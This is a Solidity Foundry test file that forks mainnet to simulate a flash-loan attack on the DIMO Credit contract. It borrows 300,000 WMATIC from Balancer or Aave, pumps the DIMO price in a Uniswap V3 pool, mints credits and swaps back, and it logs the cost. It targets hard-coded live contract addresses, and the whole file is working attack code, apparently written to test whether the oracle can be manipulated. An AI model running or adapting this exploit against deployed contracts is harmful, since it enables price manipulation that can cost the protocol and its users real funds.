// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import "forge-std/Test.sol";
import "forge-std/console.sol";
interface IERC20 { function balanceOf(address) external view returns(uint256); function approve(address,uint256) external returns(bool); function transfer(address,uint256) external returns(bool); }
interface IWMATIC is IERC20 { function deposit() external payable; }
interface IUniV3Pool { function swap(address recipient,bool zeroForOne,int256 amountSpecified,uint160 sqrtPriceLimitX96,bytes calldata data) external returns(int256,int256); }
interface ITwapV3 { function getAmountUsdPerToken() external returns(uint256,uint256); }
interface IDimoCredit { function mint(address,uint256,bytes calldata) external; function totalSupply() external view returns(uint256); function receiver() external view returns(address); }
interface IBalancerVault {
 function flashLoan(address recipient,address[] memory tokens,uint256[] memory amounts,bytes memory userData) external;
}
interface IAavePool {
 function flashLoanSimple(address receiverAddress,address asset,uint256 amount,bytes calldata params,uint16 referralCode) external;
}
contract FlashDimoTest is Test {
 IUniV3Pool constant POOL = IUniV3Pool(0x41e64a5Bc929fA8E6a9C8d7E3b81A13b21Ff3045);
 IWMATIC constant WMATIC = IWMATIC(0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270);
 IERC20 constant DIMO = IERC20(0xE261D618a959aFfFd53168Cd07D12E37B26761db);
 ITwapV3 constant TWAP = ITwapV3(0x9F69397e4DA560A5189d8cEC1f2c0B6354d48c01);
 IDimoCredit constant DCX = IDimoCredit(0x7186F9aC35d24c9a4cf1E58a797c04DF1b334322);
 IBalancerVault constant VAULT = IBalancerVault(0xBA12222222228d8Ba445958a75a0704d566BF2C8);
 IAavePool constant AAVE = IAavePool(0x794a61358D6845594F94dc1DB02A252b5b4814aD);
 uint160 constant MIN_SQRT=4295128740; uint160 constant MAX_SQRT=1461446703485210103287273052203988822378723970341;
 uint256 public loss;
 bytes32 public kind;
 receive() external payable {}
 function uniswapV3SwapCallback(int256 a0,int256 a1,bytes calldata) external { require(msg.sender==address(POOL)); if(a0>0) WMATIC.transfer(msg.sender,uint256(a0)); if(a1>0) DIMO.transfer(msg.sender,uint256(a1)); }
 function _swap(bool z,int256 amt) internal returns(int256,int256){ uint160 lim=z?MIN_SQRT+1:MAX_SQRT-1; return POOL.swap(address(this),z,amt,lim,""); }
 function _pumpMintReverse(uint256 pumpW) internal {
   uint256 w0=WMATIC.balanceOf(address(this));
   _swap(true,int256(pumpW));
   DIMO.approve(address(DCX),type(uint256).max);
   DCX.mint(address(this),1_000_000 ether,"");
   _swap(false,int256(DIMO.balanceOf(address(this))));
   loss=w0-WMATIC.balanceOf(address(this));
   console.log("pumpW",pumpW);
   console.log("WMATIC loss in callback (including DIMO paid to receiver)",loss);
 }
 function receiveFlashLoan(address[] memory,uint256[] memory amounts,uint256[] memory feeAmounts,bytes memory) external {
   require(msg.sender==address(VAULT));
   console.log("balancer feeAmount",feeAmounts[0]);
   _pumpMintReverse(amounts[0]);
   WMATIC.transfer(address(VAULT), amounts[0]+feeAmounts[0]);
 }
 function executeOperation(address asset,uint256 amount,uint256 premium,address initiator,bytes calldata) external returns(bool) {
   require(msg.sender==address(AAVE));
   console.log("aave premium",premium,"initiator",initiator==address(this));
   _pumpMintReverse(amount);
   WMATIC.approve(address(AAVE),amount+premium);
   return true;
 }
 function test_balancer_flashloan_300k() public {
   vm.deal(address(this),35_000 ether); WMATIC.deposit{value:35_000 ether}();
   uint256 pre=WMATIC.balanceOf(address(this));
   address[] memory toks=new address[](1); toks[0]=address(WMATIC);
   uint256[] memory amts=new uint256[](1); amts[0]=300_000 ether;
   VAULT.flashLoan(address(this),toks,amts,"");
   uint256 post=WMATIC.balanceOf(address(this));
   console.log("balancer pre",pre); console.log("balancer post",post); console.log("balancer total own loss",pre-post);
   require(post>0,"repay failed");
 }
 function test_aave_flashloan_300k() public {
   vm.deal(address(this),35_000 ether); WMATIC.deposit{value:35_000 ether}();
   uint256 pre=WMATIC.balanceOf(address(this));
   AAVE.flashLoanSimple(address(this),address(WMATIC),300_000 ether,"",0);
   uint256 post=WMATIC.balanceOf(address(this));
   console.log("aave pre",pre); console.log("aave post",post); console.log("aave total own loss",pre-post);
   require(post>0,"repay failed");
 }
}
